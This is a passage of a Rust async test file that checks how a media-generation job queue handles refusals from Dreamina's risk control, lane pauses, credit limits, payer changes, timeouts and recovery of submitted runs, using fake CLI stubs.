                empty.iter().skip(offset).take(50).map(|node| json!({ "nodeId": node, "type": "image", "status": "empty", "tags": [] })).collect();
            return ok(json!({ "items": page, "total": empty.len(), "hasMore": offset + 50 < empty.len(), "offset": offset }));
        }
        self.inner.run(args, timeout, cancel).await
    }
}

/// A refused submission ends its job as failed within two minutes, with Dreamina's reason, that nothing was made and what
/// to do. Its lane then sends nothing: the queued jobs say why they wait and until when, and one can be canceled. After
/// the pause one job is sent; refused too, it makes the next pause longer, and once one is taken the others follow.
#[tokio::test(start_paused = true)]
async fn a_refused_submission_fails_its_job_and_pauses_its_lane_which_goes_on_with_one_job() {
    let io = mixdog_rt::testing::tokens().durability_io;
    let dir = tempfile::tempdir().unwrap();
    let cli = RiskControl::new("run");
    let dreamina = stationary(cli.clone(), dir.path(), io);
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    let jobs = MediaJobs::new(Arc::new(MediaStore::new(dir.path(), io)), DreaminaTestGenerator::new(dreamina), Some(1));
    let mut ids = Vec::new();
    for _ in 0..5 {
        ids.push(jobs.start(&plain_picture()).await.unwrap()["id"].as_str().unwrap().to_owned());
    }
    let began = tokio::time::Instant::now();
    let failed = ended(&jobs, &ids[0]).await;
    assert!(began.elapsed() < Duration::from_secs(120), "{:?}", began.elapsed());
    assert_eq!((failed["status"].as_str(), failed["errorCode"].as_str()), (Some("failed"), Some("MEDIA_REFUSED")), "{failed}");
    let error = failed["error"].as_str().unwrap();
    assert!(error.contains(REFUSED) && error.contains("Nothing was made") && error.contains("wait a while"), "{error}");
    assert!(!read_submissions(&dir.path().join("media")).contains_key(&ids[0]), "nothing is left to collect");

    let listed = jobs.list();
    for id in &ids[1..] {
        let waiting = listed.iter().find(|job| job["id"] == id.as_str()).unwrap();
        assert_eq!((waiting["status"].as_str(), waiting["waitingFor"].as_str()), (Some("queued"), Some("providerLimit")), "{waiting}");
        assert!(waiting["waitReason"].as_str().unwrap().contains(REFUSED) && waiting["waitUntil"].is_string(), "{waiting}");
    }
    assert_eq!(jobs.cancel(&ids[4]).await["canceled"], true);
    let late = jobs.start(&plain_picture()).await.unwrap();
    assert_eq!((late["status"].as_str(), late["waitingFor"].as_str()), (Some("queued"), Some("providerLimit")), "{late}");

    tokio::time::sleep(Duration::from_secs(4 * 60)).await;
    assert_eq!(cli.sent(), 1, "nothing is sent during the pause");
    assert_eq!(ended(&jobs, &ids[1]).await["errorCode"], "MEDIA_REFUSED");
    assert_eq!(cli.sent(), 2, "one job asks");
    tokio::time::sleep(Duration::from_secs(14 * 60)).await;
    assert_eq!(cli.sent(), 2, "the pause is longer now");
    cli.refusing.store(false, Ordering::SeqCst);
    for id in [&ids[2], &ids[3], &late["id"].as_str().unwrap().to_owned()] {
        let done = ended(&jobs, id).await;
        assert!(done["status"] == "done" && done.get("waitReason").is_none(), "{done}");
    }
    assert_eq!(cli.sent(), 5, "no job is sent twice");
}

/// Jobs already on their way when one is refused do not submit into the refusal: they wait as the queued ones do, keep
/// their slots, can be canceled, and one of them asks after each pause; once it is taken the rest go at once.
#[tokio::test(start_paused = true)]
async fn jobs_on_their_way_when_one_is_refused_wait_with_the_lane() {
    let io = mixdog_rt::testing::tokens().durability_io;
    let dir = tempfile::tempdir().unwrap();
    let cli = RiskControl::new("run");
    let dreamina = stationary(cli.clone(), dir.path(), io);
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    let jobs = MediaJobs::new(Arc::new(MediaStore::new(dir.path(), io)), DreaminaTestGenerator::new(dreamina), Some(5));
    let mut ids = Vec::new();
    for _ in 0..5 {
        let started = jobs.start(&plain_picture()).await.unwrap();
        assert_eq!(started["status"], "running", "{started}");
        ids.push(started["id"].as_str().unwrap().to_owned());
    }
    tokio::time::sleep(Duration::from_secs(4 * 60)).await;
    assert_eq!(cli.sent(), 1, "the others had their price approved, and did not submit");
    // Past the time a job keeps its slot, within the pause after the second refusal.
    tokio::time::sleep(Duration::from_secs(14 * 60)).await;
    assert_eq!(cli.sent(), 2, "one asked and was refused");
    let mut waiting: Vec<String> = Vec::new();
    for id in &ids {
        let job = jobs.get(id).unwrap();
        if job["status"] == "failed" {
            continue;
        }
        assert_eq!((job["status"].as_str(), job["waitingFor"].as_str()), (Some("queued"), Some("providerLimit")), "{job}");
        assert!(job["waitReason"].as_str().unwrap().contains(REFUSED), "{job}");
        waiting.push(id.clone());
    }
    assert_eq!(waiting.len(), 3);
    let canceled = waiting.pop().unwrap();
    assert_eq!(jobs.cancel(&canceled).await["canceled"], true);
    assert_eq!(ended(&jobs, &canceled).await["status"], "canceled");
    cli.refusing.store(false, Ordering::SeqCst);
    for id in &waiting {
        let done = ended(&jobs, id).await;
        assert!(done["status"] == "done" && done.get("waitReason").is_none(), "{done}");
    }
    let sent = cli.sent.lock().unwrap().clone();
    assert_eq!(sent.len(), 4, "{sent:?}");
    assert!(sent[2].1 - sent[1].1 >= Duration::from_secs(15 * 60), "{sent:?}");
    assert!(sent[3].1 - sent[2].1 < Duration::from_secs(5), "the submission taken lets the next go, not its picture: {sent:?}");
}

/// An error that is no refusal of Dreamina's risk control pauses nothing: its job is settled as any, the next goes as
/// its slot comes free. From the job that asks after a pause it neither makes that longer nor ends it.
#[tokio::test(start_paused = true)]
async fn an_unclear_error_neither_starts_nor_lengthens_the_pause() {
    let io = mixdog_rt::testing::tokens().durability_io;
    let dir = tempfile::tempdir().unwrap();
    let cli = RiskControl::new("run");
    *cli.answer.lock().unwrap() = "The request could not be completed.";
    let dreamina = stationary(cli.clone(), dir.path(), io);
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    let jobs = MediaJobs::new(Arc::new(MediaStore::new(dir.path(), io)), DreaminaTestGenerator::new(dreamina), Some(1));
    let mut ids = Vec::new();
    for _ in 0..4 {
        ids.push(jobs.start(&plain_picture()).await.unwrap()["id"].as_str().unwrap().to_owned());
    }
    tokio::time::sleep(Duration::from_secs(10)).await;
    let next = jobs.get(&ids[1]).unwrap();
    assert_eq!((cli.sent(), next["waitingFor"].as_str()), (1, Some("laneSlot")), "the first keeps its slot until it is settled: {next}");
    *cli.answer.lock().unwrap() = REFUSED;
    assert_eq!(ended(&jobs, &ids[0]).await["status"], "failed");
    assert_eq!(ended(&jobs, &ids[1]).await["errorCode"], "MEDIA_REFUSED");
    *cli.answer.lock().unwrap() = "The request could not be completed.";
    ended(&jobs, &ids[2]).await;
    *cli.answer.lock().unwrap() = REFUSED;
    ended(&jobs, &ids[3]).await;
    let at: Vec<u64> = cli.sent.lock().unwrap().windows(2).map(|pair| (pair[1].1 - pair[0].1).as_secs()).collect();
    assert!(at[0] < 60 && (300..310).contains(&at[1]) && (60..70).contains(&at[2]), "seconds between submissions: {at:?}");
    assert!(jobs.start(&plain_picture()).await.unwrap()["waitUntil"].is_string(), "the second refusal pauses on");
}

/// A job that waited out a pause in its run is charged only to the account it was submitted for and within the credit limit
/// as it is then: another account connected meanwhile, or a price now over the limit, ends it with nothing sent.
#[tokio::test(start_paused = true)]
async fn a_job_that_waited_out_a_pause_is_checked_for_its_payer_and_the_credit_limit_again() {
    let io = mixdog_rt::testing::tokens().durability_io;
    for (other_account, code) in [(true, "MEDIA_PAYER_CHANGED"), (false, "MEDIA_CREDIT_LIMIT")] {
        let dir = tempfile::tempdir().unwrap();
        let cli = RiskControl::new("run");
        let dreamina = stationary(cli.clone(), dir.path(), io);
        dreamina.set(&json!({ "connected": true })).await.unwrap();
        let jobs = MediaJobs::new(Arc::new(MediaStore::new(dir.path(), io)), DreaminaTestGenerator::new(dreamina.clone()), Some(2));
        let mut ids = Vec::new();
        for _ in 0..2 {
            ids.push(jobs.start(&plain_picture()).await.unwrap()["id"].as_str().unwrap().to_owned());
        }
        tokio::time::sleep(Duration::from_secs(2 * 60)).await;
        cli.refusing.store(false, Ordering::SeqCst);
        if other_account {
            cli.inner.user.store(2, Ordering::SeqCst);
            dreamina.set(&json!({ "connected": true })).await.unwrap();
        } else {
            dreamina.set(&json!({ "creditLimit": 5 })).await.unwrap();
        }
        let mut codes = Vec::new();
        for id in &ids {
            codes.push(ended(&jobs, id).await["errorCode"].as_str().unwrap().to_owned());
        }
        codes.sort();
        assert_eq!(codes, [code, "MEDIA_REFUSED"]);
        assert_eq!(cli.sent(), 1, "{code}: nothing is sent after the change");
    }
}

/// The same for a rework and a batch of them, which name no price but a ceiling: it is the limit as it is after the wait.
#[tokio::test(start_paused = true)]
async fn a_rework_that_waited_out_a_pause_keeps_its_payer_and_takes_the_new_credit_limit() {
    struct Paused(AtomicBool, watch::Sender<()>);
    impl super::dreamina::SubmissionHook for Paused {
        fn try_mark_submitted(&self) -> bool {
            true
        }
        fn clear_submitted(&self) {}
        fn lane_wait(&self) -> Option<super::hold::LaneWait> {
            let until = Some(mixdog_rt::time::Instant::now() + Duration::from_secs(300));
            (!self.0.swap(true, Ordering::SeqCst)).then(|| super::hold::LaneWait { until, changed: self.1.subscribe() })
        }
    }
    for sources in [1, 2] {
        for other_account in [false, true] {
            let (_dir, cli, dreamina) = connected(6).await;
            let job = format!("paused-rework-{sources}-{other_account}");
            let _hook = super::dreamina::register_submitted_hook(&job, Arc::new(Paused(AtomicBool::new(false), watch::channel(()).0)));
            let mut options = json!({ "resolution": "4K" });
            options[super::dreamina::JOB_ID_OPTION] = json!(job);
            options[super::dreamina::PAYER_OPTION] = json!(dreamina.payer().await);
            let mut pictures = Vec::new();
            for _ in 0..sources {
                pictures.push(finished_image().await);
            }
            let change = async {
                tokio::time::sleep(Duration::from_secs(60)).await;
                if other_account {
                    cli.user.store(2, Ordering::SeqCst);
                    dreamina.set(&json!({ "connected": true })).await.unwrap();
                }
                dreamina.set(&json!({ "creditLimit": 77 })).await.unwrap();
            };
            let (made, ()) = tokio::join!(generate(&dreamina, ("image", EDIT_UPSCALE), options, pictures, &[]), change);
            let sent = runs_of(&cli, &["node", "upscale"]);
            if other_account {
                assert_eq!(made.unwrap_err().code.as_deref(), Some("MEDIA_PAYER_CHANGED"), "{job}");
                assert!(sent.is_empty(), "{job}: {sent:?}");
            } else {
                made.unwrap();
                assert_eq!(value_of(&sent[0], "--credit-ceiling"), "77", "{job}");
            }
        }
    }
}

/// A cutout is charged only to who paid for its picture: with another account connected while the picture was made, the
/// picture is handed over as it is.
#[tokio::test(start_paused = true)]
async fn a_cutout_is_not_charged_to_an_account_connected_while_its_picture_was_made() {
    let io = mixdog_rt::testing::tokens().durability_io;
    let dir = tempfile::tempdir().unwrap();
    let cli = Unfinished::new();
    let dreamina = stationary(cli.clone(), dir.path(), io);
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    let jobs = MediaJobs::new(Arc::new(MediaStore::new(dir.path(), io)), DreaminaTestGenerator::new(dreamina.clone()), Some(1));
    let mut request = plain_picture();
    request["options"]["background"] = json!("transparent");
    let id = jobs.start(&request).await.unwrap()["id"].as_str().unwrap().to_owned();
    tokio::time::sleep(Duration::from_secs(30)).await;
    let submit = read_submissions(&dir.path().join("media"))[&id].submit_id.clone();
    cli.inner.user.store(2, Ordering::SeqCst);
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    cli.done.lock().unwrap().push(submit);
    let done = ended(&jobs, &id).await;
    assert_eq!(done["status"], "done", "{done}");
    assert!(done["warning"].as_str().unwrap().contains("account or space"), "{done}");
    assert!(runs_of(&cli.inner, &["node", "cutout"]).is_empty());
}

/// A refusal pauses the account it was given to: another one connected meanwhile makes its pictures at once, though jobs
/// of the first wait in their runs, and the first is still paused when it is connected again.
#[tokio::test(start_paused = true)]
async fn a_refusal_pauses_only_the_account_it_was_given_to() {
    let io = mixdog_rt::testing::tokens().durability_io;
    let dir = tempfile::tempdir().unwrap();
    let cli = RiskControl::new("run");
    let dreamina = stationary(cli.clone(), dir.path(), io);
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    let jobs = MediaJobs::new(Arc::new(MediaStore::new(dir.path(), io)), DreaminaTestGenerator::new(dreamina.clone()), Some(2));
    for _ in 0..4 {
        jobs.start(&plain_picture()).await.unwrap();
    }
    tokio::time::sleep(Duration::from_secs(60)).await;
    cli.refusing.store(false, Ordering::SeqCst);
    cli.inner.user.store(2, Ordering::SeqCst);
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    let mut others = Vec::new();
    for _ in 0..2 {
        let other = jobs.start(&plain_picture()).await.unwrap();
        assert_eq!(other["status"], "running", "{other}");
        others.push(other["id"].as_str().unwrap().to_owned());
    }
    for id in &others {
        assert_eq!(ended(&jobs, id).await["status"], "done");
    }
    assert_eq!(cli.sent(), 3);
    cli.inner.user.store(1, Ordering::SeqCst);
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    let back = jobs.start(&plain_picture()).await.unwrap();
    assert_eq!((back["status"].as_str(), back["waitingFor"].as_str()), (Some("queued"), Some("providerLimit")), "{back}");
}

/// A run answered with an error seconds before a restart is judged no sooner than one followed on: its record may still
/// come.
#[tokio::test(start_paused = true)]
async fn a_restart_does_not_shorten_the_wait_before_an_unclear_run_is_judged() {
    let io = mixdog_rt::testing::tokens().durability_io;
    let dir = tempfile::tempdir().unwrap();
    let media = dir.path().join("media");
    let (id, submit) = left_charged(dir.path(), Duration::from_secs(5), 1).await.remove(0);
    let cli = RiskControl::new("run");
    cli.refused.lock().unwrap().push(submit);
    cli.empty.lock().unwrap().push(read_submissions(&media)[&id].node_id.clone());
    super::dreamina::mutate_submissions(&media, |map| {
        map[&id]["said"] = json!(REFUSED);
        map[&id]["saidAt"] = json!(super::store::now_ms() - 5_000);
        true
    })
    .unwrap();
    let jobs = MediaJobs::new(Arc::new(MediaStore::new(dir.path(), io)), DreaminaTestGenerator::new(stationary(cli.clone(), dir.path(), io)), Some(4));
    tokio::time::sleep(Duration::from_secs(20)).await;
    assert!(runs_of(&cli.inner, &["operation", "wait"]).is_empty(), "it is asked about half a minute after it was answered");
    tokio::time::sleep(Duration::from_secs(10)).await;
    assert_eq!(jobs.get(&id).unwrap()["errorCode"], "MEDIA_REFUSED");
}

/// Every other kind of run refused so ends the same way, a cutout with its picture handed over, and none is sent twice.
#[tokio::test(start_paused = true)]
async fn a_refused_rework_batch_or_cutout_ends_as_refused() {
    let io = mixdog_rt::testing::tokens().durability_io;
    for sources in [1, 2] {
        let dir = tempfile::tempdir().unwrap();
        let cli = RiskControl::new("upscale");
        let dreamina = stationary(cli.clone(), dir.path(), io);
        dreamina.set(&json!({ "connected": true })).await.unwrap();
        let mut pictures = Vec::new();
        for _ in 0..sources {
            pictures.push(finished_image().await);
        }
        let failure = generate(&dreamina, ("image", EDIT_UPSCALE), json!({ "resolution": "4K" }), pictures, &[]).await.unwrap_err();
        assert_eq!(failure.code.as_deref(), Some("MEDIA_REFUSED"), "{sources}: {}", failure.message);
        assert!(failure.message.contains(REFUSED), "{sources}: {}", failure.message);
        assert!(dreamina.pending_submissions().await.is_empty(), "{sources}");
        assert_eq!(cli.sent(), 1, "{sources}");
    }
    let dir = tempfile::tempdir().unwrap();
    let cli = RiskControl::new("cutout");
    let dreamina = stationary(cli.clone(), dir.path(), io);
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    let kept = generate_image(&dreamina, json!({ "aspectRatio": "1:1", "resolution": "2K", "background": "transparent" })).await.unwrap();
    let warning = kept.warning.unwrap();
    assert!(warning.contains("Dreamina refused its removal") && warning.contains(REFUSED), "{warning}");
    assert_eq!(cli.sent(), 1);
}

/// Runs journaled with Dreamina's refusal by a release that followed them on end as refused at the next start, however
/// old, with one listing of the canvas for all; one whose node is not empty, and one submitted without an error, may
/// have run: they stay journaled and are followed. Until Dreamina takes a run again, one job goes at a time.
#[tokio::test(start_paused = true)]
async fn runs_journaled_with_a_refusal_end_as_refused_at_the_next_start() {
    let io = mixdog_rt::testing::tokens().durability_io;
    let dir = tempfile::tempdir().unwrap();
    let media = dir.path().join("media");
    let runs = left_charged(dir.path(), Duration::from_secs(2 * 3600), 5).await;
    let journal = read_submissions(&media);
    let cli = RiskControl::new("run");
    cli.refusing.store(false, Ordering::SeqCst);
    super::dreamina::mutate_submissions(&media, |map| {
        for (index, (id, submit)) in runs.iter().enumerate() {
            cli.refused.lock().unwrap().push(submit.clone());
            if index != 3 {
                cli.empty.lock().unwrap().push(journal[id].node_id.clone());
            }
            if index != 4 {
                map[id]["said"] = json!(REFUSED);
            }
        }
        true
    })
    .unwrap();
    let jobs = MediaJobs::new(Arc::new(MediaStore::new(dir.path(), io)), DreaminaTestGenerator::new(stationary(cli.clone(), dir.path(), io)), Some(4));
    for (id, _) in &runs[..3] {
        let shown = jobs.get(id).unwrap();
        assert!(shown["errorCode"] != MEDIA_TIMEOUT, "{shown}");
        let failed = ended(&jobs, id).await;
        assert_eq!(failed["errorCode"], "MEDIA_REFUSED", "{failed}");
    }
    tokio::time::sleep(Duration::from_secs(5)).await;
    assert_eq!(runs_of(&cli.inner, &["node", "ls"]).len(), 1);
    assert!(runs_of(&cli.inner, &["node", "run"]).is_empty(), "nothing is sent again");
    let mut left: Vec<String> = read_submissions(&media).into_keys().collect();
    let mut open = vec![runs[3].0.clone(), runs[4].0.clone()];
    left.sort();
    open.sort();
    assert_eq!(left, open);
    let done = jobs.start(&plain_picture()).await.unwrap();
    assert_eq!(done["status"], "running", "the refusal is two hours old: one job asks: {done}");
    assert_eq!(jobs.start(&plain_picture()).await.unwrap()["status"], "queued");
    assert_eq!(ended(&jobs, done["id"].as_str().unwrap()).await["status"], "done");
}

/// A run Dreamina answers without an error but as still running, with the error of its submission, goes on: it is neither
/// ended nor taken off the canvas, and its result is collected.
#[tokio::test(start_paused = true)]
async fn a_run_answered_as_running_without_an_error_is_followed_to_its_end() {
    struct Running(Arc<FakeCli>, AtomicUsize);
    #[async_trait]
    impl DreaminaCli for Running {
        async fn installed(&self) -> bool {
            true
        }
        async fn install(&self, terminal: &str, command: &str) -> Result<(), String> {
            self.0.install(terminal, command).await
        }
        async fn run(&self, args: Vec<String>, timeout: Duration, cancel: Option<CancellationToken>) -> CliReply {
            if args.starts_with(&["operation".to_owned(), "wait".to_owned()]) && self.1.fetch_add(1, Ordering::SeqCst) < 5 {
                return ok(json!({ "operationRef": args[2], "state": "running", "resources": [],
                    "submission": { "state": "completed", "resubmittable": false },
                    "submissionError": { "code": 1, "message": "The request could not be completed." } }));
            }
            self.0.run(args, timeout, cancel).await
        }
    }
    let io = mixdog_rt::testing::tokens().durability_io;
    let dir = tempfile::tempdir().unwrap();
    let inner = FakeCli::new(6);
    let dreamina = stationary(Arc::new(Running(inner.clone(), AtomicUsize::new(0))), dir.path(), io);
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    let jobs = MediaJobs::new(Arc::new(MediaStore::new(dir.path(), io)), DreaminaTestGenerator::new(dreamina), Some(4));
    let id = jobs.start(&plain_picture()).await.unwrap()["id"].as_str().unwrap().to_owned();
    let began = tokio::time::Instant::now();
    assert_eq!(ended(&jobs, &id).await["status"], "done");
    assert!((40..60).contains(&began.elapsed().as_secs()), "five queries while pictures finish: {:?}", began.elapsed());
    assert_eq!(runs_of(&inner, &["node", "run"]).len(), 1);
}

/// The job once `is` holds for it.
async fn once(jobs: &MediaJobs, id: &str, is: impl Fn(&Value) -> bool) -> Value {
    loop {
        if let Some(job) = jobs.get(id).filter(|job| is(job)) {
            return job;
        }
        tokio::time::sleep(Duration::from_secs(1)).await;
    }
}

/// A charged picture without a result for an hour ends its job as timed out, for whoever waits on it, while its run is
/// still asked about: a result hours later, the ended row long swept, is saved and shown as done, no running row between.
#[tokio::test(start_paused = true)]
async fn a_charged_run_without_a_result_times_out_its_job_and_is_collected_once_it_answers() {
    let io = mixdog_rt::testing::tokens().durability_io;
    let dir = tempfile::tempdir().unwrap();
    let cli = Unfinished::new();
    let dreamina = stationary(cli.clone(), dir.path(), io);
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    let (wall, start) = (Marks::default().now, tokio::time::Instant::now());
    let began = wall();
    let clock = Marks { now: Arc::new(move || began + i64::try_from(start.elapsed().as_millis()).unwrap()), ..Marks::default() };
    let store = Arc::new(MediaStore::with_marks(dir.path(), io, clock));
    let jobs = MediaJobs::new(store.clone(), DreaminaTestGenerator::new(dreamina), Some(1));
    let id = jobs.start(&plain_picture()).await.unwrap()["id"].as_str().unwrap().to_owned();
    tokio::time::sleep(Duration::from_secs(55 * 60)).await;
    assert_eq!(jobs.get(&id).unwrap()["status"], "running");
    tokio::time::sleep(Duration::from_secs(6 * 60)).await;
    let ended = jobs.get(&id).unwrap();
    assert_eq!((ended["status"].as_str(), ended["errorCode"].as_str()), (Some("failed"), Some(MEDIA_TIMEOUT)), "{ended}");
    let said = ended["error"].as_str().unwrap();
    assert!(said.contains("timed out") && said.contains("project-1") && !said.contains("credit"), "{said}");
    let submit = read_submissions(&dir.path().join("media"))[&id].submit_id.clone();

    let mut events = jobs.subscribe();
    tokio::time::sleep(Duration::from_secs(3 * 3600)).await;
    jobs.list();
    assert!(jobs.get(&id).is_none(), "the ended row leaves the table as any other");
    cli.done.lock().unwrap().push(submit);
    let done = once(&jobs, &id, |job| job["status"] == "done").await;
    assert!(done["assetId"].is_string() && done["error"].is_null() && done["errorCode"].is_null(), "{done}");
    assert_eq!(store.assets_of_job(&id).unwrap().len(), 1);
    while let Ok(event) = events.try_recv() {
        assert!(!matches!(&event, JobEvent::Changed(job) if job["status"] == "running"), "{event:?}");
    }
    assert_eq!(runs_of(&cli.inner, &["node", "run"]).len(), 1, "the run is sent once");
    assert!(read_submissions(&dir.path().join("media")).is_empty());
}

/// Runs left for days are timed out at the next start and asked about at once and then every ten minutes. Canceling one
/// ends that until the next start; stopping its recovery lets it go; one that needs a sign-in says so.
#[tokio::test(start_paused = true)]
async fn runs_left_for_days_are_timed_out_at_the_next_start_and_still_asked_about_until_stopped() {
    let io = mixdog_rt::testing::tokens().durability_io;
    let dir = tempfile::tempdir().unwrap();
    let media = dir.path().join("media");
    let runs = left_charged(dir.path(), Duration::from_secs(55 * 3600), 3).await;
    let [(canceled, canceled_submit), (stopped, stopped_submit), (kept, kept_submit)] = <[_; 3]>::try_from(runs).unwrap();
    let cli = Unfinished::new();
    let dreamina = stationary(cli.clone(), dir.path(), io);
    let jobs = MediaJobs::new(Arc::new(MediaStore::new(dir.path(), io)), DreaminaTestGenerator::new(dreamina.clone()), Some(4));
    for id in [&canceled, &stopped, &kept] {
        let ended = jobs.get(id).unwrap();
        assert_eq!((ended["status"].as_str(), ended["errorCode"].as_str()), (Some("failed"), Some(MEDIA_TIMEOUT)), "{ended}");
        assert!(ended["endedAt"].is_i64(), "{ended}");
    }
    tokio::time::sleep(Duration::from_secs(65)).await;
    assert_eq!(cli.windows_of(&kept_submit), ["0"]);

    assert_eq!(jobs.cancel(&canceled).await["alreadySubmitted"], json!(true));
    dreamina.set(&json!({ "stopRecovery": { "job": stopped, "confirmed": true } })).await.unwrap();
    cli.signed_out.store(true, Ordering::SeqCst);
    tokio::time::sleep(Duration::from_secs(3600)).await;
    assert_eq!(cli.windows_of(&canceled_submit).len(), 1);
    assert_eq!(jobs.get(&canceled).unwrap()["errorCode"], MEDIA_ALREADY_SUBMITTED);
    assert_eq!(cli.windows_of(&stopped_submit).len(), 1);
    assert!((6..=7).contains(&cli.windows_of(&kept_submit).len()), "{:?}", cli.windows_of(&kept_submit));
    let waiting = jobs.get(&kept).unwrap();
    assert_eq!(waiting["status"], "failed", "{waiting}");
    assert!(waiting["error"].as_str().unwrap().contains("sign in again") && waiting.get("waitingFor").is_none(), "{waiting}");
    let mut journaled: Vec<String> = read_submissions(&media).into_keys().collect();
    journaled.sort();
    let mut left = vec![canceled, kept.clone()];
    left.sort();
    assert_eq!(journaled, left);

    cli.signed_out.store(false, Ordering::SeqCst);
    cli.done.lock().unwrap().push(kept_submit);
    once(&jobs, &kept, |job| job["status"] == "done").await;
}

/// A run whose progress Dreamina reports moving is not cut off by the clock; once it stands still it is.
#[tokio::test(start_paused = true)]
async fn a_run_whose_progress_moves_is_timed_out_only_once_it_stands_still() {
    let io = mixdog_rt::testing::tokens().durability_io;
    let dir = tempfile::tempdir().unwrap();
    let cli = Unfinished::new();
    cli.moving.store(true, Ordering::SeqCst);
    let dreamina = stationary(cli.clone(), dir.path(), io);
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    let jobs = MediaJobs::new(Arc::new(MediaStore::new(dir.path(), io)), DreaminaTestGenerator::new(dreamina), Some(1));
    let id = jobs.start(&plain_picture()).await.unwrap()["id"].as_str().unwrap().to_owned();
    tokio::time::sleep(Duration::from_secs(3 * 3600)).await;
    assert_eq!(jobs.get(&id).unwrap()["status"], "running");
    cli.moving.store(false, Ordering::SeqCst);
    tokio::time::sleep(Duration::from_secs(3600 + 60)).await;
    assert_eq!(jobs.get(&id).unwrap()["errorCode"], MEDIA_TIMEOUT);
}

/// A cutout without a result times the job out rather than handing its picture over with the background: the picture is
/// not fetched again while the cutout is asked about, and comes transparent once that ends.
#[tokio::test(start_paused = true)]
async fn a_cutout_without_a_result_times_out_its_job_and_comes_transparent_later() {
    let io = mixdog_rt::testing::tokens().durability_io;
    let dir = tempfile::tempdir().unwrap();
    let media = dir.path().join("media");
    let cli = Unfinished::new();
    let dreamina = stationary(cli.clone(), dir.path(), io);
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    let jobs = MediaJobs::new(Arc::new(MediaStore::new(dir.path(), io)), DreaminaTestGenerator::new(dreamina), Some(1));
    let id = transparent_job(&jobs, 1).await;
    tokio::time::sleep(Duration::from_secs(60)).await;
    cli.done.lock().unwrap().push(read_submissions(&media)[&id].submit_id.clone());
    let ended = ended(&jobs, &id).await;
    assert_eq!((ended["status"].as_str(), ended["errorCode"].as_str()), (Some("failed"), Some(MEDIA_TIMEOUT)), "{ended}");
    tokio::time::sleep(Duration::from_secs(3600)).await;
    assert_eq!(runs_of(&cli.inner, &["resource", "download"]).len(), 1, "the picture is fetched once");
    let cutouts = read_submissions(&media)[&id].cutouts.clone();
    assert_eq!(cutouts.len(), 1);
    cli.done.lock().unwrap().push(cutouts[0].submit_id.clone());
    let done = once(&jobs, &id, |job| job["status"] == "done").await;
    assert!(done.get("warning").is_none(), "it comes without its background: {done}");
    assert_eq!(runs_of(&cli.inner, &["node", "cutout"]).len(), 1, "one cutout is charged");
}

/// Its cutouts are refused while `refusing`, then each is answered once `answer` is open.
struct HeldCutouts {
    inner: Arc<Unfinished>,
    refusing: AtomicBool,
    sent: AtomicUsize,
    answer: watch::Sender<bool>,
}

#[async_trait]
impl DreaminaCli for HeldCutouts {
    async fn installed(&self) -> bool {
        true
    }

    async fn install(&self, terminal: &str, command: &str) -> Result<(), String> {
        self.inner.install(terminal, command).await
    }

    async fn run(&self, args: Vec<String>, timeout: Duration, cancel: Option<CancellationToken>) -> CliReply {
        if args.starts_with(&["node".to_owned(), "cutout".to_owned()]) {
            self.sent.fetch_add(1, Ordering::SeqCst);
            if !self.refusing.load(Ordering::SeqCst) {
                let _ = self.answer.subscribe().wait_for(|open| *open).await;
            }
            if self.refusing.load(Ordering::SeqCst) {
                return ok(json!({ "items": [{ "error": { "message": REFUSED } }] }));
            }
        }
        self.inner.run(args, timeout, cancel).await
    }
}

/// A picture collected late asks for its lane after a pause with its cutout, its ended row swept before that or while the
/// answer is awaited: nothing else goes meanwhile, and the answer, taken or refused, lets the lane go on.
#[tokio::test(start_paused = true)]
async fn a_lane_goes_on_after_a_late_cutout_asked_for_it_whose_row_was_swept() {
    let io = mixdog_rt::testing::tokens().durability_io;
    for (swept_before, refused) in [(false, false), (true, false), (false, true), (true, true)] {
        let case = format!("swept before it asks: {swept_before}, refused: {refused}");
        let dir = tempfile::tempdir().unwrap();
        let media = dir.path().join("media");
        let inner = Unfinished::new();
        let cli = Arc::new(HeldCutouts { inner: inner.clone(), refusing: AtomicBool::new(true), sent: AtomicUsize::new(0), answer: watch::channel(false).0 });
        let dreamina = stationary(cli.clone(), dir.path(), io);
        dreamina.set(&json!({ "connected": true })).await.unwrap();
        let (wall, start) = (Marks::default().now, tokio::time::Instant::now());
        let began = wall();
        let clock = Marks { now: Arc::new(move || began + i64::try_from(start.elapsed().as_millis()).unwrap()), ..Marks::default() };
        let jobs = MediaJobs::new(Arc::new(MediaStore::with_marks(dir.path(), io, clock)), DreaminaTestGenerator::new(dreamina), Some(4));
        let late = transparent_job(&jobs, 1).await;
        assert_eq!(ended(&jobs, &late).await["errorCode"], MEDIA_TIMEOUT, "{case}");

        let paused = transparent_job(&jobs, 1).await;
        tokio::time::sleep(Duration::from_secs(10)).await;
        inner.done.lock().unwrap().push(read_submissions(&media)[&paused].submit_id.clone());
        assert!(ended(&jobs, &paused).await["warning"].as_str().unwrap().contains(REFUSED), "{case}");
        cli.refusing.store(false, Ordering::SeqCst);
        if swept_before {
            tokio::time::sleep(Duration::from_secs(11 * 60)).await;
            jobs.list();
            assert!(jobs.get(&late).is_none(), "{case}");
        }
        inner.done.lock().unwrap().push(read_submissions(&media)[&late].submit_id.clone());
        while cli.sent.load(Ordering::SeqCst) < 2 {
            tokio::time::sleep(Duration::from_secs(1)).await;
        }
        tokio::time::sleep(Duration::from_secs(11 * 60)).await;
        jobs.list();
        assert!(jobs.get(&late).is_none(), "{case}");
        let next = jobs.start(&plain_picture()).await.unwrap();
        assert_eq!((next["status"].as_str(), next["waitingFor"].as_str()), (Some("queued"), Some("providerInFlight")), "{case}: {next}");
        let next = next["id"].as_str().unwrap().to_owned();

        cli.refusing.store(refused, Ordering::SeqCst);
        cli.answer.send_replace(true);
        tokio::time::sleep(Duration::from_secs(60)).await;
        let shown = jobs.get(&next).unwrap();
        if refused {
            assert_eq!((shown["status"].as_str(), shown["waitUntil"].is_string()), (Some("queued"), true), "{case}: {shown}");
            tokio::time::sleep(Duration::from_secs(15 * 60)).await;
        } else {
